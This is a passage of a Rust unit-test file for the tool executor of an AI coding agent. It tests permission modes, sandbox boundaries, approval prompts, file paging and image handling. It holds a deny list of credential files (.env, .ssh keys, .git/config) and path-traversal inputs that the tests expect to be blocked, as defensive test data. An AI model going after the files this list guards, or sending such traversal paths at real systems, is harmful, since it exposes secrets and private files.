// =============================================================================
// SinoCode Tools - 工具执行器：单元测试 part 1
// =============================================================================

use super::*;
use crate::types::ShellKind;

// ══════════════════════════════════════════════════════════════════
// v1.0.437：受保护文件的「完全访问放行」
//
// 用户诉求：「在完全访问的情况下，不要限制对 .env 文件的访问，
// 不然会经常导致读取失败」。这组用例锁死三条边界：
// ① full 模式放行 .env；② 非 full 模式**仍拦截**（不能顺手把防护也删了）；
// ③ 无论何种模式，路径遍历（..）都不放行。
// ══════════════════════════════════════════════════════════════════

pub(super) fn protected_ctx(permission_mode: &str) -> ToolContext {
    ToolContext {
        permission_mode: Arc::new(RwLock::new(permission_mode.to_string())),
        protected_files: vec![".env".to_string()],
        ..Default::default()
    }
}

// ══════════════════════════════════════════════════════════════════
// v1.0.437：check_command 的「进程不存在」必须**可行动**
//
// 真实场景（2026-10-06 会话）：模型查 flutter build apk 的后台进程，
// 得到「后台进程 55 不存在」，无从判断该换 ID 还是重新启动命令，
// 只能拿同一个失效 ID 反复重试。
//
// 契约：报错必须同时给出 ①成因说明 ②当前有效 ID（或明确说没有）
// ③可执行的处理方式 —— 三者缺一，模型就无法自我纠正。
// ══════════════════════════════════════════════════════════════════

#[tokio::test]
async fn check_command_missing_id_gives_actionable_error() {
    let dir = TempDir::new().unwrap();
    let ex = ToolExecutor::new(
        std::sync::Arc::new(ToolRegistry::default()),
        test_context(dir.path()),
    );

    let err = ex
        .check_background_process(55)
        .await
        .expect_err("不存在的后台进程应报错");
    let msg = format!("{}", err);

    assert!(msg.contains("不存在"), "应说明进程不存在，实际: {}", msg);
    assert!(
        msg.contains("run_command"),
        "应说明 ID 来源是 run_command，实际: {}",
        msg
    );
    assert!(
        msg.contains("没有任何") || msg.contains("存活"),
        "应说明当前是否存在存活进程，实际: {}",
        msg
    );
    assert!(
        msg.contains("处理方式"),
        "必须给出可行动的处理建议（模型据此自我纠正），实际: {}",
        msg
    );
}

#[test]
fn full_permission_mode_allows_protected_env_read() {
    let c = protected_ctx("full");
    assert!(
        !ToolExecutor::is_protected_file_hit(true, &c.protected_files, ".env"),
        "完全访问模式下 .env 不应被拦截（v1.0.437）"
    );
}

#[test]
fn recommended_mode_still_protects_env() {
    let c = protected_ctx("recommended");
    assert!(
        ToolExecutor::is_protected_file_hit(false, &c.protected_files, ".env"),
        "recommended 模式必须继续保护 .env（不得顺手删掉防护）"
    );
}

/// 回归（2026-12-19-r2）：读侧放开围栏后仍保留受保护文件底线，但旧实现只在
/// relative_to_root 精确/前缀匹配时生效；根外绝对路径回落为完整路径时
/// `.env`/`.ssh/` 永远命中不了。必须按路径组件/后缀命中（同 sandbox 口径）。
#[test]
fn protected_file_hit_matches_absolute_and_nested_paths() {
    let files = vec![
        ".env".to_string(),
        ".git/config".to_string(),
        ".ssh/".to_string(),
    ];
    assert!(
        ToolExecutor::is_protected_file_hit(false, &files, "C:/Users/x/.env"),
        "根外绝对路径 .env 必须命中受保护文件底线"
    );
    assert!(
        ToolExecutor::is_protected_file_hit(false, &files, "C:/Users/x/proj/.git/config"),
        "根外绝对路径 .git/config 必须命中"
    );
    assert!(
        ToolExecutor::is_protected_file_hit(false, &files, "C:/Users/x/.ssh/id_rsa"),
        "根外绝对路径 .ssh/ 下文件必须命中"
    );
    assert!(
        ToolExecutor::is_protected_file_hit(false, &files, "src/.env"),
        "嵌套路径 .env 也必须命中"
    );
    assert!(
        !ToolExecutor::is_protected_file_hit(false, &files, "C:/Users/x/env.txt"),
        "非受保护文件名不得误伤"
    );
    assert!(
        !ToolExecutor::is_protected_file_hit(true, &files, "C:/Users/x/.env"),
        "full 模式照旧放行受保护文件"
    );
}

/// 回归（2026-12-19-r2）：推荐模式下根外绝对路径 .env 的 read_file 预检必须
/// 仍返回受保护文件拒绝（此前回落绝对路径后不命中，会放行读取）。
#[test]
fn outside_root_absolute_env_read_still_blocked() {
    let (ctx, _) = outside_sandbox_ctx("recommended");
    let ex = ToolExecutor::new(std::sync::Arc::new(ToolRegistry::default()), ctx);
    let outside_env = std::env::temp_dir().join(".env");
    let args = serde_json::json!({"file_path": outside_env.to_string_lossy()});
    let reason = ex
        .check_permission("read_file", &args)
        .expect("根外绝对路径 .env 仍应被受保护文件底线拦截");
    assert!(reason.contains(".env"), "实际: {reason}");
}

#[test]
fn full_mode_still_protects_other_protected_entries() {
    // 关键边界：full 放行的判据是「**是否命中** protected_files」，
    // 而不是「是否包含 .env」。因此名单里的其它条目（此处 .git/config）
    // 在**非 full** 模式下必须照常拦截 —— 否则这条放行就成了
    // 「有人把 .env 加进名单就等于关掉全部防护」的后门。
    let files = vec![".env".to_string(), ".git/config".to_string()];
    assert!(
        ToolExecutor::is_protected_file_hit(false, &files, ".git/config"),
        "非 full 模式下名单里的其它条目必须照常拦截"
    );
    // 名单之外的路径本就不受本函数影响
    assert!(
        !ToolExecutor::is_protected_file_hit(false, &files, "src/main.rs"),
        "不在名单内的普通文件不应被拦截"
    );
}

#[test]
fn full_permission_does_not_bypass_path_traversal() {
    // 端到端：全权模式下 .. 仍必须被拦（这是安全底线，不在放开范围内）
    let dir = TempDir::new().unwrap();
    let ctx = ToolContext {
        working_dir: dir.path().to_string_lossy().to_string(),
        permission_mode: Arc::new(RwLock::new("full".to_string())),
        protected_files: vec![".env".to_string()],
        ..Default::default()
    };
    let r = resolve_path("subdir/../../outside.txt", &ctx);
    assert!(
        r.is_err(),
        "全权模式下路径遍历必须仍被拒绝，实际 Ok: {:?}",
        r.ok()
    );
}

// ══════════════════════════════════════════════════════════════════
// v1.0.438：沙箱外路径 —— 读写一律「不直接失败」
// （v1.0.670 参考 DSH fs-sandbox：本节契约现针对**写侧** resolve_path /
//  edit_file；只读工具读取不围项目根，不再弹审批——见 read_file_outside_*）
//
// 用户诉求原文：「如果是沙箱外的文件，不管是读还是写，都不能直接失败，
// 全权情况下要直接允许，其它情况下则弹出权限请求。」
//
// 契约：
// - full  → 直接放行（读写都是）
// - 非 full → 返回 **PermissionDenied**（不是 ExecutionFailed），
//   因为只有前者会被 Agent 的 `is_permission_denial` 捕获并弹权限对话框。
//   若返回普通错误，对话框永不弹 —— 这正是 v1.0.437 修过的断链。
// ══════════════════════════════════════════════════════════════════

/// 造一个「工作目录 + 目标绝对路径在别处」的场景
pub(super) fn outside_sandbox_ctx(permission_mode: &str) -> (ToolContext, std::path::PathBuf) {
    let dir = TempDir::new().unwrap();
    let other = TempDir::new().unwrap();
    let target = other.path().join("data.txt");
    let ctx = ToolContext {
        working_dir: dir.path().to_string_lossy().to_string(),
        permission_mode: Arc::new(RwLock::new(permission_mode.to_string())),
        ..Default::default()
    };
    (ctx, target)
}

#[test]
fn full_permission_allows_outside_sandbox_path_for_read_and_write() {
    let (ctx, target) = outside_sandbox_ctx("full");
    let p = target.to_string_lossy().to_string();

    // 读侧：resolve_path 是读写共用的入口
    let r = resolve_path(&p, &ctx);
    assert!(
        r.is_ok(),
        "全权模式下沙箱外路径必须放行（读），实际 Err: {:?}",
        r.err()
    );

    // 写侧同走 resolve_path（execute_edit_file_full_content / execute_edit_file 都调它）
    let r2 = resolve_path(&p, &ctx);
    assert!(r2.is_ok(), "全权模式下沙箱外路径必须放行（写）");

    // 路径遍历仍不放行（安全底线）
    let evil = format!("{}/../x", target.to_string_lossy());
    assert!(
        resolve_path(&evil, &ctx).is_err(),
        "全权放行沙箱外路径 ≠ 放行路径遍历"
    );
}

#[test]
fn non_full_permission_outside_sandbox_yields_permission_denied() {
    // 关键：必须是 PermissionDenied —— Agent 据此弹权限对话框。
    // 若变成 ExecutionFailed，用户永远看不到「本次允许/加入白名单」。
    for mode in ["recommended", "restricted"] {
        let (ctx, target) = outside_sandbox_ctx(mode);
        let p = target.to_string_lossy().to_string();
        match resolve_path(&p, &ctx) {
            Err(ToolError::PermissionDenied(msg)) => {
                // 报错文案必须可行动：告诉用户怎么办
                assert!(
                    msg.contains("项目根目录") && msg.contains("白名单"),
                    "{} 模式的报错应说明「沙箱外」并给出处理方式，实际: {}",
                    mode,
                    msg
                );
            }
            Err(other) => panic!(
                "{} 模式应返回 PermissionDenied（触发权限请求），实际: {:?}",
                mode, other
            ),
            Ok(_) => panic!("{} 模式不应放行沙箱外路径", mode),
        }
    }
}

#[test]
fn check_permission_flags_outside_path_for_prompting() {
    // 写侧（edit_file）预检查仍要在执行前拦截并触发审批（DSH：沙箱只围 mutation）。
    // v1.0.536：沙箱外检查自 check_path_permission 迁到 permission_rejection
    // 的授权短路之后（见该函数 4.5 步），预检查入口统一为 check_permission。
    let (ctx, target) = outside_sandbox_ctx("recommended");
    let ex = ToolExecutor::new(Arc::new(ToolRegistry::default()), ctx);
    let args = serde_json::json!({
        "file_path": target.to_string_lossy(),
        "content": "x"
    });
    let reason = ex.check_permission("edit_file", &args);
    assert!(
        reason.is_some(),
        "非全权写沙箱外路径时预检查应给出拦截理由（以触发权限请求）"
    );
    let msg = reason.unwrap();
    assert!(
        msg.contains("项目根目录"),
        "预检查报错应说明路径在项目根之外，实际: {}",
        msg
    );
}

/// v1.0.670：Windows 下 Git Bash 的 `/tmp/x` 必须映射到 `%TEMP%\x`（不是 `D:\tmp\x`）。
///
/// 2026-12-19 13:15 会话：`run_command` 用 `> /tmp/ws_test.log` 写日志，模型随后
/// `read_file("/tmp/ws_test.log")` 却得到 `D:\tmp\ws_test.log` 不存在——跨工具
/// 路径不一致导致多轮失败 + 一次无谓审批。映射后 read_file 能读到同一份文件。
#[test]
fn read_path_maps_git_bash_tmp_on_windows() {
    let (ctx, _) = outside_sandbox_ctx("recommended");
    let resolved = resolve_read_path("/tmp/sinocode-read-path-test.log", &ctx).unwrap();
    assert_eq!(
        resolved.file_name().and_then(|n| n.to_str()),
        Some("sinocode-read-path-test.log")
    );
    #[cfg(windows)]
    {
        let actual_parent = resolved
            .parent()
            .expect("映射后的路径必须有父目录")
            .canonicalize()
            .unwrap();
        let expected_parent = std::env::temp_dir().canonicalize().unwrap();
        assert_eq!(
            actual_parent,
            expected_parent,
            "Windows 下 /tmp 应映射到 %TEMP%（Git Bash 语义），实际: {}",
            resolved.display()
        );
    }
}

/// v1.0.670 端到端：`run_command`（Git Bash）写 `/tmp/x` 后，推荐模式下
/// `read_file("/tmp/x")` 无需审批且能读到同一文件（Windows 专用）。
#[cfg(windows)]
#[tokio::test]
async fn read_file_posix_tmp_reads_git_bash_temp_without_approval() {
    let (ctx, _) = outside_sandbox_ctx("recommended");
    let ex = ToolExecutor::new(Arc::new(ToolRegistry::default()), ctx);
    let name = format!("sinocode_tmp_read_test_{}.log", std::process::id());
    let real_path = std::env::temp_dir().join(&name);
    std::fs::write(&real_path, "from-bash-tmp").unwrap();
    let posix_path = format!("/tmp/{name}");
    let args = serde_json::json!({ "file_path": posix_path });

    assert!(
        ex.check_permission("read_file", &args).is_none(),
        "推荐模式下 /tmp 读取不得弹审批"
    );
    let result = ex.execute("read_file", &args).await.unwrap();
    assert!(
        result.success,
        "应读到 Git Bash 临时目录文件: {:?}",
        result.error
    );
    assert!(result
        .content
        .as_deref()
        .unwrap_or("")
        .contains("from-bash-tmp"));
    let _ = std::fs::remove_file(&real_path);
}

/// v1.0.670（参考 DSH `dsh-fs-sandbox` / `dsh-tool-fs`）：读取不受项目根围栏。
///
/// 文件沙箱只约束写入/mutation，只读工具不因路径在项目根外或 `..` 触发审批。
/// 2026-12-19 13:15 会话实证：推荐模式下 `read_file "/tmp/ws_test.log"` 被
/// `PermissionDenied: 路径超出项目范围` 转成审批条，用户被迫点「始终允许」。
#[test]
fn read_file_outside_sandbox_needs_no_approval() {
    let (ctx, target) = outside_sandbox_ctx("recommended");
    let ex = ToolExecutor::new(Arc::new(ToolRegistry::default()), ctx);
    let read_args = serde_json::json!({"file_path": target.to_string_lossy()});
    assert!(
        ex.check_permission("read_file", &read_args).is_none(),
        "推荐模式下读项目根外文件不得触发审批（DSH：read 不围栏）"
    );
    assert!(
        !ex.needs_user_approval("read_file", &read_args),
        "read_file 是低风险只读工具，不应进入审批"
    );
    // 相对路径的 `..` 读取同样不触发审批
    assert!(
        ex.check_permission("read_file", &serde_json::json!({"file_path": "../x.txt"}))
            .is_none(),
        "只读工具不应因 .. 触发沙箱审批"
    );
    // 写侧仍受围栏：edit_file 沙箱外必须走审批
    let write_args = serde_json::json!({
        "file_path": target.to_string_lossy(),
        "content": "x"
    });
    let reason = ex
        .check_permission("edit_file", &write_args)
        .expect("写沙箱外路径仍应要求审批");
    assert!(reason.contains("项目根目录"), "实际: {reason}");
}

/// 回归（v1.0.536，用户实测 TUI 仓库外绝对路径读取无条件失败）：
/// 写侧沙箱外拒绝必须可被「本次允许/本会话允许」解锁；allow 规则不得静默开边界。
#[test]
fn sandbox_outside_write_is_grantable_but_allow_rule_cannot_open_boundary() {
    let (ctx, target) = outside_sandbox_ctx("recommended");
    let ex = ToolExecutor::new(Arc::new(ToolRegistry::default()), ctx);
    let args = serde_json::json!({
        "file_path": target.to_string_lossy(),
        "content": "x"
    });
    assert!(
        ex.grant_can_unblock("edit_file", &args),
        "沙箱外写拒绝必须可被「本次允许/本会话允许」解锁（拒绝文案承诺的按键必须存在）"
    );
    assert!(
        !ex.allow_rule_can_unblock("edit_file", &args),
        "allow 规则解不开沙箱外拒绝（持久规则不许静默开边界）"
    );
}

/// 端到端：推荐模式下仓库外 read_file 无需审批直接可读；写入仍需批准。
#[tokio::test]
async fn outside_sandbox_read_unconfined_while_write_requires_grant() {
    let (ctx, target) = outside_sandbox_ctx("recommended");
    // 夹具里的「另一个」临时目录出函数即被删除，这里重建目录再写文件
    std::fs::create_dir_all(target.parent().unwrap()).unwrap();
    std::fs::write(&target, "outside-ok").unwrap();
    let ex = ToolExecutor::new(Arc::new(ToolRegistry::default()), ctx);
    let read_args = serde_json::json!({"file_path": target.to_string_lossy()});
    let write_args = serde_json::json!({
        "file_path": target.to_string_lossy(),
        "content": "outside-written"
    });

    // 读取：推荐模式直接成功，无需审批
    assert!(
        ex.check_permission("read_file", &read_args).is_none(),
        "读不围栏：预检查必须放行"
    );
    let result = ex
        .execute("read_file", &read_args)
        .await
        .expect("仓库外读取不应返回权限错误");
    assert!(result.success, "读取应成功，实际: {:?}", result.error);
    assert!(result
        .content
        .as_deref()
        .unwrap_or("")
        .contains("outside-ok"));

    // 写入：批准前仍返回权限拒绝错误（Agent 据此弹审批）
    assert!(ex.check_permission("edit_file", &write_args).is_some());
    match ex.execute("edit_file", &write_args).await {
        Err(ToolError::PermissionDenied(msg)) => {
            assert!(
                msg.contains("沙箱外") || msg.contains("项目根"),
                "应为沙箱外拒绝，实际: {msg}"
            );
        }
        other => panic!("批准前写应返回权限拒绝错误，实际: {other:?}"),
    }

    // 批准（本次允许）后：预检查放行（短路）+ 写执行成功
    let _grant = ex.approve_once("edit_file", None);
    assert!(
        ex.check_permission("edit_file", &write_args).is_none(),
        "批准后预检查应短路放行"
    );
    let result = ex.execute("edit_file", &write_args).await.unwrap();
    assert!(
        result.success,
        "批准后仓库外写入应成功，实际: {:?}",
        result.error
    );
    assert_eq!(std::fs::read_to_string(&target).unwrap(), "outside-written");
}

// ── v1.0.426 双额度模型（脚本可见额度 > 模型可见额度）────────────────────
//
// 这是「脚本Substitution + 沙箱内过滤」能否真正省 token 的根：
// 脚本必须看到比模型更多的数据，否则 rhai 里做的聚合/过滤只是在
// 重复模型已经看到的东西，省不了任何 token。

/// 端到端验证：同一份大文件，脚本侧看到的数据必须显著多于模型侧。
///
/// 这是「沙箱内过滤、只让摘要见模型」能否省 token 的直接证据 ——
/// 若两者看到同样多，脚本做的任何聚合都只是重复模型已有的工作。
#[tokio::test]
async fn script_sees_more_than_model_end_to_end() {
    let temp_dir = tempfile::tempdir().unwrap();
    let file_path = temp_dir.path().join("big.txt");
    // 构造远超模型额度（50KB）但低于脚本额度（1MiB）的文件
    let body: String = (0..8000).map(|i| format!("row-{} data\n", i)).collect();
    tokio::fs::write(&file_path, &body).await.unwrap();

    let executor = ToolExecutor::new(
        std::sync::Arc::new(ToolRegistry::default()),
        test_context(temp_dir.path()),
    );
    let args = serde_json::json!({"file_path": "big.txt"});

    let model_side = executor.execute("read_file", &args).await.unwrap();
    let script_side = executor
        .execute_for_script("read_file", &args)
        .await
        .unwrap();

    let model_len = model_side.content.as_deref().unwrap_or_default().len();
    let script_len = script_side.content.as_deref().unwrap_or_default().len();

    assert!(
        script_len >= model_len,
        "脚本可见量不得低于模型可见量：script={} model={}",
        script_len,
        model_len
    );
    // read_file 的 10MB 上下文预算本就高于两个额度，两侧都应接近完整；
    // 真正体现差异的是自带 50KB 自我截断的工具，见 script_mode_* 系列测试。
    assert!(
        script_len > 50 * 1024,
        "脚本应能看到超过模型额度的内容，实际 {} 字节",
        script_len
    );
}

// =========================================================================
// v1.0.428：大文件分页读取
// =========================================================================

/// 超过一页时，必须给出可解析的续读信号，且 next_offset 是**真实累计位置**
///
/// # 这条测试在防什么
///
/// 旧实现只在「字节预算耗尽」时提示续读，且提示里的 offset 用的是
/// 「本次显示行数」而非「累计位置」—— 从第 100 行续读时它会让模型
/// 重新从第 0 行开始，于是模型反复读同一段，永远读不到后面的内容。
#[tokio::test]
async fn read_file_pages_and_reports_true_next_offset() {
    let dir = tempfile::tempdir().unwrap();
    let p = dir.path().join("long.txt");
    // 5000 行，远超默认页 2000 行
    let body: String = (0..5000).map(|i| format!("line-{}\n", i)).collect();
    std::fs::write(&p, &body).unwrap();

    let ex = ToolExecutor::new(
        std::sync::Arc::new(ToolRegistry::default()),
        test_context(dir.path()),
    );

    // 第 1 页
    let r1 = ex
        .execute("read_file", &serde_json::json!({"file_path": "long.txt"}))
        .await
        .unwrap();
    let c1 = r1.content.unwrap_or_default();
    assert!(
        c1.contains("[PAGING next_offset=2000 "),
        "第 1 页应给出 next_offset=2000，实际输出:\n{}",
        &c1[..c1.len().min(400)]
    );
    assert!(c1.contains("has_more=true"), "必须声明还有后续");
    assert!(c1.contains("status=PARTIAL"), "不能自称读完了");

    // 第 2 页：offset 必须接着 2000，且能真正拿到新内容
    let r2 = ex
        .execute(
            "read_file",
            &serde_json::json!({"file_path":"long.txt", "offset": 2000}),
        )
        .await
        .unwrap();
    let c2 = r2.content.unwrap_or_default();
    assert!(
        c2.contains("line-2000"),
        "第 2 页首行应为 line-2000，实际:\n{}",
        &c2[..c2.len().min(200)]
    );
    // 读到第 4000 行后，仍应有后续
    assert!(
        c2.contains("[PAGING next_offset=4000 "),
        "第 2 页应给出 4000"
    );

    // 最后一页：必须明确表示读完了
    let r3 = ex
        .execute(
            "read_file",
            &serde_json::json!({"file_path":"long.txt", "offset": 4000}),
        )
        .await
        .unwrap();
    let c3 = r3.content.unwrap_or_default();
    assert!(
        !c3.contains("has_more=true"),
        "最后一页不得再声称有后续:\n{}",
        &c3[..c3.len().min(200)]
    );
    assert!(c3.contains("status=COMPLETE"), "最后一页应为 COMPLETE");
    assert!(c3.contains("line-4999"), "末行内容应可见");
}

/// read_file 图片直读：图片必须作为多模态结果返回，而不是被二进制检测拒掉。
#[tokio::test]
async fn read_file_returns_images_as_multimodal_result() {
    let dir = tempfile::tempdir().unwrap();
    let p = dir.path().join("shot.png");
    // 合法 PNG 文件头（8 字节）；本条只验证格式判定与投递路径，不做解码
    std::fs::write(&p, [0x89u8, b'P', b'N', b'G', 0x0D, 0x0A, 0x1A, 0x0A]).unwrap();

    let ex = ToolExecutor::new(
        std::sync::Arc::new(ToolRegistry::default()),
        test_context(dir.path()),
    );
    let r = ex
        .execute("read_file", &serde_json::json!({"file_path": "shot.png"}))
        .await
        .unwrap();

    assert!(r.success);
    assert_eq!(r.images.len(), 1, "图片应挂到 images，而不是被当作文本读取");
    assert_eq!(r.images[0].media_type, "image/png");
    let content = r.content.unwrap_or_default();
    assert!(
        content.contains("IMAGE_READ_META"),
        "正文应给出图片元信息，实际:\n{}",
        content
    );
    let details = r.details.expect("图片读取应带结构化 details");
    assert_eq!(details["kind"], "image");
}

/// 造一张指定尺寸、带噪点的 RGB 图（噪点保证 PNG 压不小，才能触发降采样路径）。
fn noise_png(width: u32, height: u32) -> Vec<u8> {
    let mut img = image::RgbImage::new(width, height);
    let mut seed: u32 = 0x1234_5678;
    for px in img.pixels_mut() {
        seed = seed.wrapping_mul(1_664_525).wrapping_add(1_013_904_223);
        *px = image::Rgb([(seed >> 16) as u8, (seed >> 8) as u8, seed as u8]);
    }
    let mut buf = Vec::new();
    img.write_to(&mut std::io::Cursor::new(&mut buf), image::ImageFormat::Png)
        .unwrap();
    buf
}

/// 超限图片必须自动降采样，而不是直接报错让模型「自行压缩」。
#[test]
fn downsample_image_shrinks_oversized_image() {
    let raw = noise_png(3000, 2400);
    assert!(
        raw.len() as u64 > 3 * 1024 * 1024,
        "夹具本身要超过 3 MB 才能触发降采样，实际 {} 字节",
        raw.len()
    );

    let (bytes, media_type, note) =
        super::super::read_file::downsample_image(&raw, "image/png").expect("大图应能降采样");
    assert_eq!(media_type, "image/jpeg", "无透明通道的照片类图应转 JPEG");
    assert!(
        bytes.len() as u64 <= 3 * 1024 * 1024,
        "降采样后仍超限：{} 字节",
        bytes.len()
    );
    assert!(
        note.contains("已从 3000×2400 缩到"),
        "说明应带原尺寸，实际：{note}"
    );

    // 重编码结果必须仍是可解码的合法图片
    let decoded = image::load_from_memory(&bytes).expect("降采样输出应可解码");
    assert!(decoded.width().max(decoded.height()) <= 2048);
    assert!((decoded.width() as u64 * decoded.height() as u64) <= 4_000_000);
}

/// 带 alpha 的图降采样后仍保留 PNG，避免透明区域被填黑。
#[test]
fn downsample_image_keeps_alpha_as_png() {
    let mut img = image::RgbaImage::new(2600, 2600);
    let mut seed: u32 = 0x9e37_79b9;
    for px in img.pixels_mut() {
        seed = seed.wrapping_mul(1_664_525).wrapping_add(1_013_904_223);
        *px = image::Rgba([(seed >> 16) as u8, seed as u8, (seed >> 8) as u8, 128]);
    }
    let mut raw = Vec::new();
    img.write_to(&mut std::io::Cursor::new(&mut raw), image::ImageFormat::Png)
        .unwrap();

    let (bytes, media_type, _) = super::super::read_file::downsample_image(&raw, "image/png")
        .expect("带 alpha 的图也应降采样");
    assert_eq!(media_type, "image/png");
    let decoded = image::load_from_memory(&bytes).unwrap();
    assert!(decoded.color().has_alpha(), "透明通道不能被丢掉");
}

/// GIF 重编码会丢帧，因此明确拒绝而不是悄悄破坏动图。
#[test]
fn downsample_image_refuses_gif() {
    let err = super::super::read_file::downsample_image(b"GIF89a", "image/gif").unwrap_err();
    assert!(
        err.contains("GIF"),
        "错误信息应说明 GIF 不做降采样，实际：{err}"
    );
}

/// 端到端：read_file 读到超限大图时应降采样并成功返回，元信息里给出换算说明。
#[tokio::test]
async fn read_file_downsamples_oversized_image() {
    let dir = tempfile::tempdir().unwrap();
    let p = dir.path().join("big.png");
    std::fs::write(&p, noise_png(3000, 2400)).unwrap();

    let ex = ToolExecutor::new(
        std::sync::Arc::new(ToolRegistry::default()),
        test_context(dir.path()),
    );
    let r = ex
        .execute("read_file", &serde_json::json!({"file_path": "big.png"}))
        .await
        .unwrap();

    assert!(r.success, "超限大图应降采样成功，而不是直接报错");
    assert_eq!(r.images.len(), 1);
    let content = r.content.unwrap_or_default();
    assert!(content.contains("已从 3000×2400 缩到"), "实际：{content}");
    let details = r.details.expect("降采样结果应带 details");
    assert_eq!(details["downsampled"], true);
    assert!(details["bytes"].as_u64().unwrap() <= 3 * 1024 * 1024);
}

/// 超过 64 MB 的「图片」必须在读盘前就被拒绝，不能先整文件读进内存。
#[tokio::test]
async fn read_file_refuses_image_over_downsample_hard_cap() {
    let dir = tempfile::tempdir().unwrap();
    let p = dir.path().join("huge.png");
    // set_len 造稀疏文件，不会真的写 64 MB 磁盘
    let f = std::fs::File::create(&p).unwrap();
    f.set_len(65 * 1024 * 1024).unwrap();

    let ex = ToolExecutor::new(
        std::sync::Arc::new(ToolRegistry::default()),
        test_context(dir.path()),
    );
    let err = ex
        .execute("read_file", &serde_json::json!({"file_path": "huge.png"}))
        .await
        .unwrap_err();
    let msg = err.to_string();
    assert!(msg.contains("自动降采样上限"), "实际：{msg}");
}

/// 空文件与「只有空行」的文件，行为与分页改造前一致
///
/// # 这条锁的是什么
///
/// 分页改造把正文切成窗口后，「文件是否只有空白」不能再靠行数推断 ——
/// `" \n"` 是 1 行而非 0 行。改为显式的 `file_is_blank` 参数传递，
/// 以保住既有语义。任何把它换回行数推断的改动都会让本测试变红。
///
/// 注意：只含空白的文件（`" \n"` / `"   "`）**本来就**显示为「第 1 行」
/// 而不是 `(空文件)` —— 格式化后的 `"     1\t "` 去掉首尾空白后是 `"1"`，
/// 非空。这是分页改造前就有的行为，本轮**没有**改变它；
/// 结构上它确实有 1 行，说成「1 行空白」比说「空文件」更准确。
/// 指纹口径分派：口径不同不得让每次编辑都被误判为「已过期」
///
/// # 这条测试在防什么
///
/// 大文件走流式登记的是 `Windowed` 指纹（窗口 + 元信息），
/// 而写侧比对时拿的是**全文**。若不按口径分派、直接拿全文哈希去比
/// 窗口哈希，**每一次编辑都会被判为过期** —— 那比不做检测更糟，
/// 因为它会把正确的编辑全拦下来，模型陷入无法推进的死局。
#[tokio::test]
async fn streaming_fingerprint_does_not_block_legit_edits() {
    let dir = tempfile::tempdir().unwrap();
    let p = dir.path().join("m.txt");
    std::fs::write(&p, "line-1\nline-2\nline-3\n").unwrap();

    let mut ctx = test_context(dir.path());
    ctx.file_fingerprints =
        std::sync::Arc::new(std::sync::Mutex::new(std::collections::HashMap::new()));

    // ① 登记一个「流式口径」指纹（模拟大文件读过的情形）
    record_streaming_fingerprint(&ctx, &p, &["line-1".to_string()]);
    let current = std::fs::read_to_string(&p).unwrap();
    assert!(
        !is_file_content_stale(&ctx, &p, &current),
        "文件未改动时不得判为过期（否则正确编辑会被误拦）"
    );

    // ② 文件被外部改写（长度变化）→ 应判为过期
    std::fs::write(&p, "line-1\nline-2\nline-3\nline-4-added\n").unwrap();
    let current2 = std::fs::read_to_string(&p).unwrap();
    assert!(
        is_file_content_stale(&ctx, &p, &current2),
        "文件被改写后应判为过期（否则模型会基于旧内容编辑）"
    );
}

/// 阈值两侧**能力必须一致**：精确 total_lines 与文件指纹都不得因体积而丢失
///
/// # 这条测试在防什么
///
/// v1.0.428 把「>8MB 走流式」当成能力分界线，于是 7.9MB 的源码文件
/// 能拿到精确行数与文件指纹，8.1MB 的却**全丢**——那是悬崖不是量级差异。
/// 后果很具体：模型看到 `total_lines=>2001` 会以为文件只有 2001 行，
/// 转而去读并不存在的第 2002 行；指纹丢失则让「先读后改」引导误判。
///
/// 修复后两侧都走「精确行数 + 某种可用指纹」，本测试锁死这一点。
#[tokio::test]
async fn stream_threshold_does_not_lose_capabilities() {
    let dir = tempfile::tempdir().unwrap();
    let ex = ToolExecutor::new(
        std::sync::Arc::new(ToolRegistry::default()),
        test_context(dir.path()),
    );

    // 造一个刚过阈值（>8MB）的文件
    let filler = "y".repeat(96);
    let mut body = String::with_capacity(9 * 1024 * 1024);
    for i in 0..100_000u64 {
        body.push_str(&format!("l{} {}\n", i, filler));
    }
    std::fs::write(dir.path().join("huge2.txt"), &body).unwrap();

    let r = ex
        .execute("read_file", &serde_json::json!({"file_path":"huge2.txt"}))
        .await
        .unwrap();
    let c = r.content.unwrap_or_default();

    // ① 精确 total_lines（不是下界）
    assert!(
        c.contains("total_lines=100000") && !c.contains("total_lines=100000+"),
        "阈值以上也必须给精确总行数，实际头部: {}",
        &c[..c.len().min(120)]
    );

    // ② 文件指纹必须已登记（否则「先读后改」引导会误判为"从未读过"）
    let mut ctx = test_context(dir.path());
    ctx.file_fingerprints =
        std::sync::Arc::new(std::sync::Mutex::new(std::collections::HashMap::new()));
    let ex2 = ToolExecutor::new(std::sync::Arc::new(ToolRegistry::default()), ctx.clone());
    let _ = ex2
        .execute("read_file", &serde_json::json!({"file_path":"huge2.txt"}))
        .await
        .unwrap();
    assert!(
        has_file_been_read(&ctx, std::path::Path::new(&dir.path().join("huge2.txt"))),
        "流式路径也必须登记文件指纹，否则「先读后改」引导会失效"
    );
}

#[tokio::test]
async fn read_file_blank_files_keep_prior_semantics() {
    let dir = tempfile::tempdir().unwrap();
    let ex = ToolExecutor::new(
        std::sync::Arc::new(ToolRegistry::default()),
        test_context(dir.path()),
    );

    // 真正的空文件（0 行）→ (空文件)
    std::fs::write(dir.path().join("empty.txt"), "").unwrap();
    let c = ex
        .execute("read_file", &serde_json::json!({"file_path": "empty.txt"}))
        .await
        .unwrap()
        .content
        .unwrap_or_default();
    assert!(
        c.contains("(空文件)"),
        "空文件应报 (空文件)，实际: {}",
        &c[..c.len().min(120)]
    );

    // 只有空白的文件：有 1 行，如实显示为第 1 行（与改造前一致）
    for (name, content) in [("nl.txt", "\n"), ("spaces.txt", "   ")] {
        std::fs::write(dir.path().join(name), content).unwrap();
        let c = ex
            .execute("read_file", &serde_json::json!({"file_path": name}))
            .await
            .unwrap()
            .content
            .unwrap_or_default();
        assert!(
            c.contains("total_lines=1") && !c.contains("(空文件)"),
            "{} 应报 1 行而非空文件，实际: {}",
            name,
            &c[..c.len().min(120)]
        );
    }
}

/// 给了 limit 但没读完时，同样**必须**给续读信号
///
/// 这是旧实现最隐蔽的漏洞：模型传 `limit=200` 读一个 1000 行的文件，
/// 旧代码什么都不提示，模型就以为文件只有 200 行。
#[tokio::test]
async fn read_file_signals_more_even_when_limit_given() {
    let dir = tempfile::tempdir().unwrap();
    let p = dir.path().join("m.txt");
    std::fs::write(
        &p,
        (0..1000).map(|i| format!("r{}\n", i)).collect::<String>(),
    )
    .unwrap();

    let ex = ToolExecutor::new(
        std::sync::Arc::new(ToolRegistry::default()),
        test_context(dir.path()),
    );
    let r = ex
        .execute(
            "read_file",
